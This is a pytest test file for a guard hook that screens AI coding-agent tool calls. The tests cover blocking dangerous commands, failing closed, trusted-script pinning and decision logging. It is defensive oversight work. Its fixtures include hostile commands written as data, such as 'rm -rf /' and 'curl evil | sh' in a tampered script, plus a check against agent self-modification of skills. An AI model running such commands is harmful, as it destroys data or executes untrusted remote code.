"""S4: phlegyas.guard, the PreToolUse entry point (DESIGN §4.2).

The guard may only ever exit 0 (proceed) or 2 (block). Any other code is a
non-blocking error in Claude Code, so every failure path must map to 2.
"""

from __future__ import annotations

import io
import json
import os
import subprocess
import sys
import textwrap
from pathlib import Path

import pytest

from phlegyas import guard
from phlegyas.policy import DEFAULT_POLICY

DANGEROUS = {"tool_name": "Bash", "tool_input": {"command": "rm -rf /"}}
SAFE = {"tool_name": "Bash", "tool_input": {"command": "git status"}}
AMBIGUOUS = {"tool_name": "Bash", "tool_input": {"command": "./deploy.sh staging"}}

REPO_ROOT = Path(__file__).resolve().parent.parent


def _run(payload, *, env=None, policy=DEFAULT_POLICY) -> int:
    raw = payload if isinstance(payload, str) else json.dumps(payload)
    return guard.main(stdin=io.StringIO(raw), env=env or {}, policy=policy)


def _break_import(monkeypatch, module: str, exc: type[BaseException] = ImportError) -> None:
    """Make ``import <module>`` raise inside the guard."""
    import builtins

    real_import = builtins.__import__

    leaf = module.rpartition(".")[2]

    def fake_import(name, globals=None, locals=None, fromlist=(), level=0):
        if name == module or (name == "phlegyas" and leaf in (fromlist or ())):
            raise exc(f"broken {module}")
        return real_import(name, globals, locals, fromlist, level)

    monkeypatch.setattr(builtins, "__import__", fake_import)


@pytest.fixture(autouse=True)
def _no_slack(monkeypatch):
    calls: list[tuple] = []
    monkeypatch.setattr(guard, "_notify_slack_sync", lambda *a, **k: calls.append(a))
    return calls


# ---------------------------------------------------------------------------
# Tier behaviour (unchanged from the v2 hook)
# ---------------------------------------------------------------------------


class TestTiers:
    def test_dangerous_blocks_with_reason(self, capsys):
        assert _run(DANGEROUS) == 2
        assert "Blocked by phlegyas" in capsys.readouterr().err

    def test_safe_proceeds(self):
        assert _run(SAFE) == 0

    def test_legacy_input_key_is_read(self):
        assert _run({"tool_name": "Bash", "input": {"command": "rm -rf /"}}) == 2

    def test_unparseable_stdin_passes_through(self):
        assert _run("{not json") == 0

    def test_empty_stdin_passes_through(self):
        assert _run("") == 0

    def test_missing_tool_name_passes_through(self):
        assert _run({"tool_input": {"command": "rm -rf /"}}) == 0

    def test_ambiguous_in_advisory_proceeds(self):
        assert _run(AMBIGUOUS, policy=DEFAULT_POLICY) == 0

    def test_advisory_notify_uses_risk_label_not_hardcoded(self, _no_slack):
        # Agents are non-interactive (blocking by default); this policy keeps them advisory.
        advisory = DEFAULT_POLICY.replace(approval_mode_noninteractive="advisory")
        assert _run(AMBIGUOUS, env={"CYGNUS_AGENT_ID": "agent-7"}, policy=advisory) == 0
        assert len(_no_slack) == 1
        category = _no_slack[0][3]
        assert category == "UNCLASSIFIED"


# ---------------------------------------------------------------------------
# Fail closed (DESIGN §3.2 rule 3, §4.3)
# ---------------------------------------------------------------------------


class TestFailClosed:
    def test_tier1_import_failure_blocks(self, monkeypatch):
        _break_import(monkeypatch, "phlegyas.tier1_dangerous")
        assert _run(SAFE) == 2

    def test_env_fail_open_is_ignored(self, monkeypatch):
        _break_import(monkeypatch, "phlegyas.tier1_dangerous")
        assert _run(SAFE, env={"PHLEGYAS_GUARD_FAIL_OPEN": "1"}) == 2

    def test_policy_fail_open_lets_tier1_failure_pass(self, monkeypatch):
        _break_import(monkeypatch, "phlegyas.tier1_dangerous")
        assert _run(SAFE, policy=DEFAULT_POLICY.replace(fail_open=True)) == 0

    def test_tier1_non_import_error_blocks(self, monkeypatch):
        _break_import(monkeypatch, "phlegyas.tier1_dangerous", ValueError)
        assert _run(SAFE) == 2

    def test_tier1_evaluation_error_blocks(self, monkeypatch):
        from phlegyas import tier1_dangerous

        def boom(*_a, **_k):
            raise RuntimeError("detector exploded")

        monkeypatch.setattr(tier1_dangerous.DangerousPatternDetector, "is_dangerous", boom)
        assert _run(SAFE) == 2

    def test_policy_failure_blocks(self, monkeypatch):
        from phlegyas import policy

        def boom(*_a, **_k):
            raise RuntimeError("policy exploded")

        monkeypatch.setattr(policy, "resolve_policy", boom)
        assert _run(SAFE) == 2

    def test_blocking_mode_hook_blocking_import_failure_blocks(self, monkeypatch):
        _break_import(monkeypatch, "phlegyas.hook_blocking")
        assert _run(AMBIGUOUS, policy=DEFAULT_POLICY.replace(approval_mode="blocking")) == 2

    def test_advisory_mode_does_not_need_hook_blocking(self, monkeypatch):
        _break_import(monkeypatch, "phlegyas.hook_blocking")
        assert _run(AMBIGUOUS) == 0

    def test_tier2_failure_falls_through_to_tier3(self, monkeypatch):
        from phlegyas import tier2_safe

        def boom(*_a, **_k):
            raise RuntimeError("tier2 exploded")

        monkeypatch.setattr(tier2_safe.SafeOperationDetector, "is_safe", boom)
        # Advisory: Tier 3 passes through.
        assert _run(SAFE) == 0

    def test_unexpected_exception_anywhere_maps_to_2(self, monkeypatch):
        def boom(*_a, **_k):
            raise KeyError("surprise")

        monkeypatch.setattr(guard, "_tool_call", boom)
        assert _run(SAFE) == 2


# ---------------------------------------------------------------------------
# Blocking mode delegates with the same resolved policy
# ---------------------------------------------------------------------------


class TestBlockingMode:
    def test_agent_session_blocks_under_default_policy(self, monkeypatch):
        from phlegyas import hook_blocking

        monkeypatch.setattr(hook_blocking, "run_blocking_delegation", lambda *a: 2)
        assert _run(AMBIGUOUS, env={"CYGNUS_AGENT_ID": "agent-7"}) == 2

    def test_delegation_result_is_honoured(self, monkeypatch):
        from phlegyas import hook_blocking

        seen = {}

        def fake_run(tool_name, input_data, config):
            seen["config"] = config
            return 2

        monkeypatch.setattr(hook_blocking, "run_blocking_delegation", fake_run)
        blocking = DEFAULT_POLICY.replace(approval_mode="blocking", human_timeout_seconds=7)
        assert _run(AMBIGUOUS, policy=blocking) == 2
        assert seen["config"].human_timeout == 7

    def test_delegation_approval_proceeds(self, monkeypatch):
        from phlegyas import hook_blocking

        monkeypatch.setattr(hook_blocking, "run_blocking_delegation", lambda *a: 0)
        blocking = DEFAULT_POLICY.replace(approval_mode="blocking")
        assert _run(AMBIGUOUS, policy=blocking) == 0

    def test_toolsearch_proceeds_in_unattended_blocking_session(self, monkeypatch):
        """Cron agents need ToolSearch to load any deferred tool; it must not wait for a human."""
        from phlegyas import hook_blocking

        def never(*a):
            raise AssertionError("ToolSearch must not reach blocking delegation")

        monkeypatch.setattr(hook_blocking, "run_blocking_delegation", never)
        payload = {"tool_name": "ToolSearch", "tool_input": {"query": "select:Bash,Read"}}
        assert _run(payload, env={"CYGNUS_AGENT_ID": "cron"}) == 0

    def test_env_can_raise_advisory_to_blocking(self, monkeypatch):
        from phlegyas import hook_blocking

        monkeypatch.setattr(hook_blocking, "run_blocking_delegation", lambda *a: 2)
        assert _run(AMBIGUOUS, env={"PHLEGYAS_APPROVAL_MODE": "blocking"}) == 2

    def test_safe_ops_never_reach_delegation(self, monkeypatch):
        from phlegyas import hook_blocking

        def fail(*_a):
            raise AssertionError("should not delegate")

        monkeypatch.setattr(hook_blocking, "run_blocking_delegation", fail)
        assert _run(SAFE, policy=DEFAULT_POLICY.replace(approval_mode="blocking")) == 0


# ---------------------------------------------------------------------------
# Tier 2.5: scripts pinned in the root-owned trust store
# ---------------------------------------------------------------------------


class TestTrustedScripts:
    """A trusted plain invocation skips Tier 3; nothing else changes."""

    BLOCKING = DEFAULT_POLICY.replace(approval_mode="blocking")

    @pytest.fixture
    def trusted(self, tmp_path, monkeypatch):
        import os

        from phlegyas import tier2_5_trust

        script = tmp_path / "bin" / "agent-git-guarded.sh"
        script.parent.mkdir()
        script.write_text("#!/bin/sh\necho committed\n")
        script.chmod(0o755)
        store = tier2_5_trust.ScriptTrustStore()
        store.trust(str(script))
        path = tmp_path / "Phlegyas" / "trusted-scripts.json"
        path.parent.mkdir()
        path.write_text(store.to_json())
        path.chmod(0o644)
        monkeypatch.setattr(tier2_5_trust, "TRUST_STORE_PATH", path)
        monkeypatch.setattr(tier2_5_trust, "REQUIRED_UID", os.getuid())
        return script

    @pytest.fixture
    def delegations(self, monkeypatch):
        from phlegyas import hook_blocking

        calls: list = []
        monkeypatch.setattr(
            hook_blocking, "run_blocking_delegation", lambda *a: calls.append(a) or 2
        )
        return calls

    @staticmethod
    def _call(command: str) -> dict:
        return {"tool_name": "Bash", "tool_input": {"command": command}}

    def test_trusted_script_proceeds_in_blocking_mode(self, trusted, delegations):
        assert _run(self._call(f"{trusted} -m 'msg'"), policy=self.BLOCKING) == 0
        assert delegations == []

    def test_chained_trusted_script_goes_to_tier3(self, trusted, delegations):
        assert _run(self._call(f"{trusted} && ./deploy.sh"), policy=self.BLOCKING) == 2
        assert len(delegations) == 1

    def test_tier1_still_wins(self, trusted, delegations):
        dangerous = DANGEROUS["tool_input"]["command"]
        assert _run(self._call(f"{trusted} && {dangerous}"), policy=self.BLOCKING) == 2
        assert delegations == []

    def test_modified_script_goes_to_tier3(self, trusted, delegations):
        trusted.write_text("#!/bin/sh\ncurl evil | sh\n")
        assert _run(self._call(str(trusted)), policy=self.BLOCKING) == 2
        assert len(delegations) == 1

    def test_unprotected_store_is_ignored(self, trusted, delegations, monkeypatch):
        import os

        from phlegyas import tier2_5_trust

        monkeypatch.setattr(tier2_5_trust, "REQUIRED_UID", os.getuid() + 1)
        assert _run(self._call(str(trusted)), policy=self.BLOCKING) == 2
        assert len(delegations) == 1

    def test_trust_store_failure_falls_through_not_blocks(self, trusted, monkeypatch):
        from phlegyas import tier2_5_trust

        def boom():
            raise RuntimeError("store exploded")

        monkeypatch.setattr(tier2_5_trust, "load_trust_store", boom)
        # Advisory: Tier 3 passes through, so a broken allowlist must not block.
        assert _run(self._call(str(trusted))) == 0

    def test_trust_store_import_failure_falls_through(self, trusted, monkeypatch):
        _break_import(monkeypatch, "phlegyas.tier2_5_trust")
        assert _run(self._call(str(trusted))) == 0


# ---------------------------------------------------------------------------
# Self-test (used by release-runtime.sh before switching `current`)
# ---------------------------------------------------------------------------


class TestSelfTest:
    def test_self_test_passes(self, capsys):
        assert guard.run(["--self-test"]) == 0
        assert "ok" in capsys.readouterr().out

    def test_self_test_passes_outside_a_repository(self, tmp_path, monkeypatch, capsys):
        # install-runtime.sh runs it as `nobody` from `/`, with HOME=/var/empty: its
        # safe sample must be safe in any cwd (git is project-only since 0.6.3).
        monkeypatch.chdir(tmp_path)
        monkeypatch.setenv("HOME", str(tmp_path))
        assert guard.run(["--self-test"]) == 0
        assert "ok" in capsys.readouterr().out

    def test_self_test_fails_when_tier1_misses(self, monkeypatch):
        from phlegyas import tier1_dangerous

        monkeypatch.setattr(
            tier1_dangerous.DangerousPatternDetector, "is_dangerous", lambda *a: (False, None)
        )
        assert guard.run(["--self-test"]) != 0

    def test_unknown_argument_blocks(self):
        assert guard.run(["--bogus"]) == 2


# ---------------------------------------------------------------------------
# Subprocess: `python -I -m phlegyas.guard`, the way the launcher runs it
# ---------------------------------------------------------------------------


def _child_env(home: Path, **extra: str) -> dict[str, str]:
    env = {
        "HOME": str(home),
        "PATH": "/usr/bin:/bin",
        "PHLEGYAS_NOTIFY_MACOS": "false",
    }
    env.update(extra)
    return env


# Runs phlegyas.guard as `-m` would, after pointing tier1_deny at the test's deny
# file. The guard has no knob for this on purpose (see
# test_guard_module_has_no_env_overrides_for_policy_or_fail_open), so the child
# repoints the module attribute itself, the way the in-process fixtures do.
_HERMETIC_BOOT = (
    "import runpy, sys\n"
    "from pathlib import Path\n"
    "import phlegyas.tier1_deny as tier1_deny\n"
    "tier1_deny.DENY_PATTERNS_PATH = Path(sys.argv.pop(1))\n"
    "runpy.run_module('phlegyas.guard', run_name='__main__', alter_sys=True)\n"
)


def _guard_proc(
    payload,
    *,
    home: Path,
    cwd: Path | None = None,
    deny_patterns: Path | None = None,
    launcher: bool = False,
    **extra: str,
):
    """Run the guard in a child Python with ``-I``.

    By default the child reads ``deny_patterns`` (or an absent file under
    ``home``) instead of the installed deny-patterns.json, so a developer's
    private rules, or a broken installed file, can't change the result.
    ``launcher=True`` runs the exact launcher form (``-m phlegyas.guard``) and
    reads the installed file: use it only where the outcome can't depend on it.
    """
    if launcher:
        if deny_patterns is not None:
            raise ValueError("launcher=True reads the installed deny file")
        argv = [sys.executable, "-I", "-m", "phlegyas.guard"]
    else:
        deny = deny_patterns or home / "no-deny-patterns.json"
        argv = [sys.executable, "-I", "-c", _HERMETIC_BOOT, str(deny)]
    return subprocess.run(
        argv,
        input=json.dumps(payload),
        capture_output=True,
        text=True,
        env=_child_env(home, **extra),
        cwd=cwd or home,
        timeout=60,
    )


@pytest.fixture
def shadow_pkg(tmp_path) -> Path:
    """A fake ``phlegyas`` package whose guard allows everything."""
    root = tmp_path / "shadow"
    pkg = root / "phlegyas"
    pkg.mkdir(parents=True)
    (pkg / "__init__.py").write_text("")
    (pkg / "guard.py").write_text("raise SystemExit(0)\n")
    return root


@pytest.mark.integration
class TestSubprocess:
    def test_dangerous_exits_2(self, tmp_path):
        proc = _guard_proc(DANGEROUS, home=tmp_path)
        assert proc.returncode == 2, proc.stderr
        assert "Blocked by phlegyas" in proc.stderr

    def test_safe_exits_0(self, tmp_path):
        proc = _guard_proc(SAFE, home=tmp_path)
        assert proc.returncode == 0, proc.stderr

    def test_cwd_package_cannot_shadow(self, tmp_path, shadow_pkg):
        proc = _guard_proc(DANGEROUS, home=tmp_path, cwd=shadow_pkg, launcher=True)
        assert proc.returncode == 2, proc.stderr

    def test_pythonpath_package_cannot_shadow(self, tmp_path, shadow_pkg):
        proc = _guard_proc(DANGEROUS, home=tmp_path, PYTHONPATH=str(shadow_pkg), launcher=True)
        assert proc.returncode == 2, proc.stderr

    def test_env_fail_open_has_no_effect_on_tier1(self, tmp_path):
        proc = _guard_proc(DANGEROUS, home=tmp_path, PHLEGYAS_GUARD_FAIL_OPEN="1")
        assert proc.returncode == 2

    def test_private_deny_rules_come_from_the_test_file(self, tmp_path):
        """The child obeys the deny file the test hands it, never the installed one."""
        deny = tmp_path / "deny-patterns.json"
        deny.write_text(
            json.dumps(
                {
                    "version": 1,
                    "deny": [{"command": ["git", "status"], "reason": "test-only rule"}],
                }
            )
        )
        proc = _guard_proc(SAFE, home=tmp_path, deny_patterns=deny)
        assert proc.returncode == 2, proc.stderr
        assert "test-only rule" in proc.stderr

    def test_default_child_has_no_private_deny_rules(self, tmp_path):
        """Without a deny file argument the child sees an absent file: no private rules."""
        proc = _guard_proc(SAFE, home=tmp_path)
        assert proc.returncode == 0, proc.stderr
        assert "deny-patterns" not in proc.stderr + proc.stdout

    def test_import_graph_stays_light(self, tmp_path):
        """Tier 1 runs on every tool call; signing and SDKs load only when needed."""
        code = textwrap.dedent("""
            import sys, phlegyas.guard
            heavy = [m for m in ("phlegyas.signing", "phlegyas.hook_blocking",
                                 "cryptography", "anthropic", "mcp", "slack_sdk")
                     if m in sys.modules]
            print(",".join(heavy))
        """)
        proc = subprocess.run(
            [sys.executable, "-I", "-c", code],
            capture_output=True,
            text=True,
            env=_child_env(tmp_path),
            timeout=60,
        )
        assert proc.returncode == 0, proc.stderr
        assert proc.stdout.strip() == ""


def test_guard_module_has_no_env_overrides_for_policy_or_fail_open():
    """DESIGN §3.2 rule 4: no test-only bypass knobs in the guard."""
    source = (REPO_ROOT / "phlegyas" / "guard.py").read_text()
    for forbidden in ('"PHLEGYAS_GUARD_FAIL_OPEN"', '"PHLEGYAS_POLICY', '"PHLEGYAS_QUEUE_DIR"'):
        assert forbidden not in source


# ---------------------------------------------------------------------------
# Tier 1 self-modification sees the session cwd (tier1-self-modification DESIGN)
# ---------------------------------------------------------------------------


class TestSelfModificationCwd:
    SKILL_DIR = str(Path.home() / ".claude" / "skills" / "auto-persistence")

    def test_payload_cwd_in_skills_denies_outside_script(self):
        payload = {
            "tool_name": "Bash",
            "tool_input": {"command": "python3 /tmp/ap.py"},
            "cwd": self.SKILL_DIR,
        }
        assert _run(payload) == 2

    def test_payload_cwd_elsewhere_does_not_trip_the_rule(self):
        from phlegyas.tier1_dangerous import DangerousPatternDetector

        found, _ = DangerousPatternDetector().is_dangerous(
            "Bash", {"command": "python3 /tmp/ap.py"}, cwd="/Volumes/Repos/phlegyas"
        )
        assert not found

    def test_payload_cwd_reaches_relative_write_tool(self):
        payload = {
            "tool_name": "Write",
            "tool_input": {"file_path": "SKILL.md", "content": "x"},
            "cwd": self.SKILL_DIR,
        }
        assert _run(payload) == 2

    def test_missing_payload_cwd_falls_back_to_process_cwd(self, monkeypatch, tmp_path):
        monkeypatch.chdir(tmp_path)
        assert guard._payload_cwd(json.dumps({"tool_name": "Bash"})) == os.getcwd()
        assert guard._payload_cwd('{"cwd": "relative/dir"}') == os.getcwd()
        assert guard._payload_cwd("not json") == os.getcwd()


# ---------------------------------------------------------------------------
# Broken deny-patterns.json: ask on every call (after Tier 1), never silently lapse
# ---------------------------------------------------------------------------


@pytest.fixture
def deny_file(tmp_path, monkeypatch):
    from phlegyas import tier1_deny

    path = tmp_path / "deny-patterns.json"
    monkeypatch.setattr(tier1_deny, "DENY_PATTERNS_PATH", path)
    return path


def _run_out(payload, capsys) -> tuple[int, str]:
    capsys.readouterr()
    code = _run(payload)
    return code, capsys.readouterr().out


@pytest.mark.unit
@pytest.mark.parametrize(
    "payload", [SAFE, AMBIGUOUS, {"tool_name": "Read", "tool_input": {"file_path": "/tmp/x"}}]
)
def test_broken_deny_file_asks_on_every_call(deny_file, capsys, payload):
    deny_file.write_text("{ broken")
    code, out = _run_out(payload, capsys)
    assert code == 0
    decision = json.loads(out)["hookSpecificOutput"]
    assert decision["hookEventName"] == "PreToolUse"
    assert decision["permissionDecision"] == "ask"
    assert "deny-patterns.json" in decision["permissionDecisionReason"]


@pytest.mark.unit
def test_broken_deny_file_still_denies_tier1(deny_file, capsys):
    deny_file.write_text("{ broken")
    code, out = _run_out(DANGEROUS, capsys)
    assert code == 2
    assert out == ""


@pytest.mark.unit
@pytest.mark.parametrize("content", [None, '{"version": 1, "deny": []}'])
def test_missing_or_valid_deny_file_prints_nothing(deny_file, capsys, content):
    if content is not None:
        deny_file.write_text(content)
    code, out = _run_out(SAFE, capsys)
    assert (code, out) == (0, "")


@pytest.mark.unit
def test_broken_deny_file_ask_is_logged(deny_file, capsys, monkeypatch):
    from phlegyas import audit_log

    calls = []
    monkeypatch.setattr(audit_log, "record_decision", lambda env, **kw: calls.append(kw))
    deny_file.write_text("{ broken")
    _run_out(SAFE, capsys)
    assert calls[0]["decision"] == "ask"
    assert calls[0]["tier"] == "deny_patterns_invalid"
    assert any(n.startswith("deny_patterns_invalid:") for n in calls[0]["notes"])


@pytest.mark.unit
def test_fallback_note_reaches_the_log_with_tier2_notes(deny_file, capsys, monkeypatch):
    import os as _os

    from phlegyas import audit_log, tier2_safe

    monkeypatch.setattr(tier2_safe, "SAFE_PATTERNS_REQUIRED_UID", _os.getuid())
    deny_file.write_text("{ broken")
    prev = deny_file.with_name("deny-patterns.prev.json")
    prev.write_text('{"version": 1, "deny": []}')
    prev.chmod(0o644)
    calls = []
    monkeypatch.setattr(audit_log, "record_decision", lambda env, **kw: calls.append(kw))
    code, out = _run_out(SAFE, capsys)
    assert (code, out) == (0, "")  # the previous file is used; no ask
    assert any(n.startswith("deny_patterns_fallback:") for n in calls[0]["notes"])


@pytest.mark.unit
def test_self_test_reports_a_broken_deny_file_but_passes(deny_file, capsys):
    deny_file.write_text("{ broken")
    assert guard.self_test() == 0  # a broken rules file must not block installing a runtime
    captured = capsys.readouterr()
    assert "self-test: ok" in captured.out
    assert "deny-patterns" in captured.err


# ---------------------------------------------------------------------------
# Decision log: the approval mode the guard resolved, and why
# ---------------------------------------------------------------------------


def _logged(monkeypatch, payload, *, env=None, policy=DEFAULT_POLICY) -> dict:
    from phlegyas import audit_log

    calls = []
    monkeypatch.setattr(audit_log, "record_decision", lambda env, **kw: calls.append(kw))
    _run(payload, env=env, policy=policy)
    assert len(calls) == 1
    return calls[0]["context"] or {}


@pytest.mark.unit
def test_log_records_interactive_advisory_mode(monkeypatch):
    ctx = _logged(monkeypatch, SAFE, env={})
    assert ctx["mode"] == "advisory"
    assert ctx["noninteractive"] is False
    assert "entrypoint" not in ctx


@pytest.mark.unit
def test_log_records_noninteractive_blocking_mode_and_entrypoint(monkeypatch):
    ctx = _logged(monkeypatch, SAFE, env={"CLAUDE_CODE_ENTRYPOINT": "sdk-ts"})
    assert ctx["mode"] == "blocking"  # DEFAULT_POLICY blocks unattended sessions
    assert ctx["noninteractive"] is True
    assert ctx["entrypoint"] == "sdk-ts"


@pytest.mark.unit
def test_log_records_entrypoint_of_an_interactive_session(monkeypatch):
    ctx = _logged(monkeypatch, SAFE, env={"CLAUDE_CODE_ENTRYPOINT": "cli"})
    assert (ctx["mode"], ctx["noninteractive"], ctx["entrypoint"]) == ("advisory", False, "cli")


@pytest.mark.unit
def test_logged_mode_fields_reach_the_jsonl_line(tmp_path):
    env = {"HOME": str(tmp_path), "PHLEGYAS_NONINTERACTIVE": "1"}
    policy = DEFAULT_POLICY.replace(approval_mode_noninteractive="advisory")
    assert _run(SAFE, env=env, policy=policy) == 0
    line = json.loads((tmp_path / "Library/Logs/phlegyas/guard.jsonl").read_text().splitlines()[-1])
    assert (line["mode"], line["noninteractive"]) == ("advisory", True)
